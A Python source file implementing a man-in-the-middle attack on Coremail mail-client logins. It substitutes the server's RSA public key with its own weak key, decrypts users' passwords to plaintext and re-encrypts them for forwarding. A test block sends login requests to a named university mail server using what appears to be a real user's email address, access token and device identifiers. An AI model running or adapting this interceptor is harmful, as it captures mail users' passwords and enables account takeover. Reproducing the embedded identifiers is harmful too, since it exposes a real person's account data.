import base64
import json
import os
from urllib.parse import urlparse, parse_qs
from cryptography.hazmat.primitives.asymmetric import rsa, padding


def int_to_hex(x: int) -> str:
    """将整数转换为小写十六进制字符串（不带 '0x' 前缀）"""
    return format(x, 'x')

def hex_to_int(s) -> int:
    """将十六进制字符串（无前缀）转换为整数"""
    return int(s, 16)

def generate_rsa_keypair(key_size=512):
    """生成 RSA 密钥对，返回 (私钥对象, 公钥对象)"""
    private_key = rsa.generate_private_key(
        public_exponent=65537,
        key_size=key_size
    )
    public_key = private_key.public_key()
    return private_key, public_key

def save_keys_to_json(filepath, private_key):
    """将 RSA 私钥参数保存为 JSON 文件，格式：{n, e, d, p, q} 均为十六进制字符串"""
    # 获取私钥的数字参数
    priv_numbers = private_key.private_numbers()
    pub_numbers = private_key.public_key().public_numbers()

    data = {
        "n": int_to_hex(pub_numbers.n),
        "e": int_to_hex(pub_numbers.e),
        "d": int_to_hex(priv_numbers.d),
        "p": int_to_hex(priv_numbers.p),
        "q": int_to_hex(priv_numbers.q)
    }
    with open(filepath, 'w') as f:
        json.dump(data, f, indent=2)  # 使用缩进便于阅读
    # print(f"RSA 密钥参数已保存至 {filepath}")


def generate_and_save_keypair(filepath: str, key_size: int = 512):
    """生成 RSA 密钥对，保存参数到 JSON，返回私钥对象"""
    private_key = rsa.generate_private_key(
        public_exponent=65537,
        key_size=key_size
    )
    # 提取参数
    priv_numbers = private_key.private_numbers()
    pub_numbers = private_key.public_key().public_numbers()
    data = {
        "n": int_to_hex(pub_numbers.n),
        "e": int_to_hex(pub_numbers.e),
        "d": int_to_hex(priv_numbers.d),
        "p": int_to_hex(priv_numbers.p),
        "q": int_to_hex(priv_numbers.q)
    }
    with open(filepath, 'w') as f:
        json.dump(data, f, indent=2)
    # print(f"生成新密钥对并保存至 {filepath}")
    return private_key


def load_key_from_json(filepath):
    """从 JSON 文件加载 RSA 参数，重建私钥对象"""
    with open(filepath, 'r') as f:
        data = json.load(f)
    # 十六进制字符串转整数
    n = hex_to_int(data["n"])
    e = hex_to_int(data["e"])
    d = hex_to_int(data["d"])
    p = hex_to_int(data["p"])
    q = hex_to_int(data["q"])

    # 计算其他必需参数：dp, dq, 和 iqmp（即 q^{-1} mod p）
    # 这些参数对于 reconstructing 私钥是必需的，cryptography 要求提供
    dp = d % (p - 1)
    dq = d % (q - 1)
    # 计算 q 模 p 的逆元
    iqmp = pow(q, -1, p)   # Python 3.8+ 支持

    # 重建私钥数字结构
    priv_numbers = rsa.RSAPrivateNumbers(
        p=p, q=q, d=d, dmp1=dp, dmq1=dq, iqmp=iqmp,
        public_numbers=rsa.RSAPublicNumbers(e=e, n=n)
    )
    private_key = priv_numbers.private_key()
    return private_key

def get_or_generate_rsa_key(filepath: str, key_size: int = 512):
    """若文件存在则读取，否则生成并保存"""
    if os.path.exists(filepath):
        return load_key_from_json(filepath)
    else:
        return generate_and_save_keypair(filepath, key_size)



def extract_sid(url: str) -> str:
    parsed = urlparse(url)
    sid = parse_qs(parsed.query).get('sid', [None])[0]
    return sid


def test_cipher(private_key,  enc_password):
    enc_password_int = int.from_bytes(enc_password, 'big')
    print("enc", int_to_hex(enc_password_int))
    priv_numbers = private_key.private_numbers()
    print("priv", int_to_hex(priv_numbers.public_numbers.n), int_to_hex(priv_numbers.d))
    password_int = pow(enc_password_int, priv_numbers.d, priv_numbers.public_numbers.n)
    print("pass_int", int_to_hex(password_int))

class MitmCoremail:
    name = "Coremail"
    ori_keys = {}
    def __init__(self):
        current_dir = os.path.dirname(os.path.abspath(__file__))
        json_file = os.path.join(current_dir, "rsa_params.json")
        # json_file = "rsa_params.json"
        self.private_key = get_or_generate_rsa_key(json_file, key_size=512)
        self.public_key = self.private_key.public_key()
        self.state = 0

    def process_client(self, client_data, conn=None):
        if self.state != 1:
            raise ValueError("此连接还未进行密钥初始化")
        data = json.loads(client_data)
        enc_password = base64.b64decode(data["password"], validate=False)
        password = self.private_key.decrypt(enc_password, padding.PKCS1v15())

        sid = extract_sid(conn.path)
        ori_key = self.ori_keys[sid]
        public_numbers = rsa.RSAPublicNumbers(e=65537, n=hex_to_int(ori_key))
        public_key = public_numbers.public_key()

        re_enc_password = public_key.encrypt(password, padding.PKCS1v15())
        forward_password = base64.b64encode(re_enc_password)

        data["password"] = password.decode('utf-8')
        info_data = json.dumps(data, separators=(',', ':'))
        data["password"] = forward_password.decode('utf-8')
        forward_data = json.dumps(data, separators=(',', ':')).encode('utf-8')

        return info_data, forward_data


    def process_server(self, server_data, conn=None):
        data = json.loads(server_data)
        ori_key = data["var"]["key"]["n"]
        sid = data["var"]["sid"]
        self.ori_keys[sid] = ori_key
        data["var"]["key"]["n"] = int_to_hex(self.public_key.public_numbers().n)
        modify_data = json.dumps(data, separators=(',', ':'))
        modify_data = modify_data.replace('{', '{\n').replace(',', ',\n')
        proceed_data = modify_data.encode('utf-8')
        self.state = 1
        return modify_data, proceed_data


if __name__ == '__main__':
    import requests

    def send_get_request(method, host, base_path: str, params: dict = None, custom_headers: dict = None, data = None):
        """
        发送带自定义头的 GET 请求。

        :param base_path: 请求路径（例如 "/coremail/s/json"）
        :param params: URL 查询参数字典（例如 {"func": "user:getPasswordKey"}）
        :param custom_headers: 自定义请求头字典（会覆盖默认头）
        :return: 响应对象
        """
        # 默认请求头（根据题目要求）
        default_headers = {
            "Cookie": "",  # 空 Cookie
            "X-CM-SERVICE": "L-Android",
            "Cache-Control": "max-age=0",
            "Accept": "text/x-json",
            "User-Agent": "DeviceInfo/L-Android (PCT-AL10; Android 10; v4.0.9.1.592)",
            "Content-Type": "text/x-json;tz=UTC;useTypeCastExtension=true;charset=UTF-8",
            # "Host": "xjglzx.icoremail.net",  # 通常 requests 会自动添加，但可手动指定
            "Connection": "Keep-Alive",
            "Accept-Encoding": "gzip"
        }
        # 合并自定义头（自定义头优先级更高）
        headers = {**default_headers, **(custom_headers or {})}

        # 构造完整 URL（自动处理参数编码）
        # 注意：实际请求时需要指定 scheme 和 host，这里使用 https 作为示例
        # 因为原报文中 Host 为 xjglzx.icoremail.net，通常使用 HTTPS
        base_url = f"https://{host}{base_path}"

        response = requests.request(method, base_url, params=params, headers=headers, data=data)
        # if type:
        #     response = requests.post(base_url, params=params, headers=headers)
        # else:
        #     # 发送 GET 请求，params 会被自动拼接到 URL 后
        #     response = requests.get(base_url, params=params, headers=headers)

        return response

    # current_dir = os.path.dirname(os.path.abspath(__file__))
    # json_file = os.path.join(current_dir, "rsa_params.json")
    # private_key = get_or_generate_rsa_key(json_file, key_size=512)
    # public_key = private_key.public_key()

    # enc_password = public_key.encrypt(b"password", padding.PKCS1v15())
    # test_cipher(private_key, enc_password)

    example_pass = b"2addb1fd10ba49c358bd3584bf092aef033fe0f6d2e9271455e91a905cf8cfe65e8e0101244ea50384f88e7e61c469923b2c88f3e0101466c7a7833716321"
    example_data = b'{"uid":"yuxiangshen@mail.ustc.edu.cn","password":"","supportSms":1,"supportDynamicPwd":true,"supportBind2FA":true,"signature":"RvuC73R4WJXmPGRth2dHhzdsxaA=","accessToken":"!L-Android:126d42d4-c353-3420-9b4d-9dcac98e6984","timestamp":"1775373781","device":{"uuid":"126d42d4-c353-3420-9b4d-9dcac98e6984","model":"PCT-AL10","os":"10","osLanguage":"CN","deviceType":"Coremail\u8bba\u5ba2","friendlyName":"HONOR V20"}}'
    # example_data = b'{"uid":"jejrj@icoremail.net","password":"eA4Kho7Ty+F8gfYQK9pkV9dpXeJ4uCfkxeSjZf8XYFf0bob2sBBuXcLAfuc3rr4QpuTMql\/q7hZUHFLPGJhqFQ==","supportSms":1,"supportDynamicPwd":true,"supportBind2FA":true,"signature":"DcU112j6ycekFXBd8IrgFXO\/OSU=","accessToken":"!L-Android:126d42d4-c353-3420-9b4d-9dcac98e6984","timestamp":"1770371145","device":{"uuid":"126d42d4-c353-3420-9b4d-9dcac98e6984","model":"PCT-AL10","os":"10","osLanguage":"CN","deviceType":"Coremail\u8bba\u5ba2","friendlyName":"HONOR V20"}}'
    path = "/coremail/s/json"
    query_params = {
        "func": "user:getPasswordKey"
    }
    # 也可以动态修改参数，例如：
    # query_params["func"] = "user:login"
    # query_params["uid"] = "test"

    resp = send_get_request("get", "mail.ustc.edu.cn", path, params=query_params)

    print("状态码:", resp.status_code)
    print("响应内容:", resp.text)

    data = json.loads(resp.text)

    n = data["var"]["key"]["n"]
    e = data["var"]["key"]["e"]
    sid = data["var"]["sid"]

    public_numbers = rsa.RSAPublicNumbers(e=hex_to_int(e), n=hex_to_int(n))
    hh = hex_to_int(example_pass)
    print(hex(hh))
    enc_password_int = pow(hh, public_numbers.e, public_numbers.n)
    hh = enc_password_int.to_bytes((enc_password_int.bit_length() + 7) // 8, byteorder='big')
    print(hh)
    encode_pass = base64.b64encode(hh)
    print(encode_pass)
    data = json.loads(example_data)
    data["password"] = encode_pass.decode('utf-8')
    forward_data = json.dumps(data, separators=(',', ':')).encode('utf-8')
    print(forward_data)

    query_params = {
        "func": "global:options"
    }
    custom_params = {
        "Content-Type": "application/x-cm-json;tz=UTC;useTypeCastExtension=true;charset=ISO-8859-1",
        "Accept": "text/x-json,application/x-cm-json,application/json"
    }
    resp = send_get_request("get", "mail.ustc.edu.cn", path, params=query_params, custom_headers = custom_params)
    print("状态码:", resp.status_code)
    print("响应内容:", resp.content.hex())

    query_params = {
        "func": "user:login",
        "sid": sid
    }
    resp = send_get_request("post", "mail.ustc.edu.cn", path, params=query_params, data=forward_data)

    print("状态码:", resp.status_code)
    print("响应内容:", resp.text)


"""
{
"code":"FA_UNAUTHORIZED",
"messages":[{
"severity":"ERROR",
"summary":"Authentication Failed!"}]}
{
"code":"FA_INVALID_PASSWORD"}"""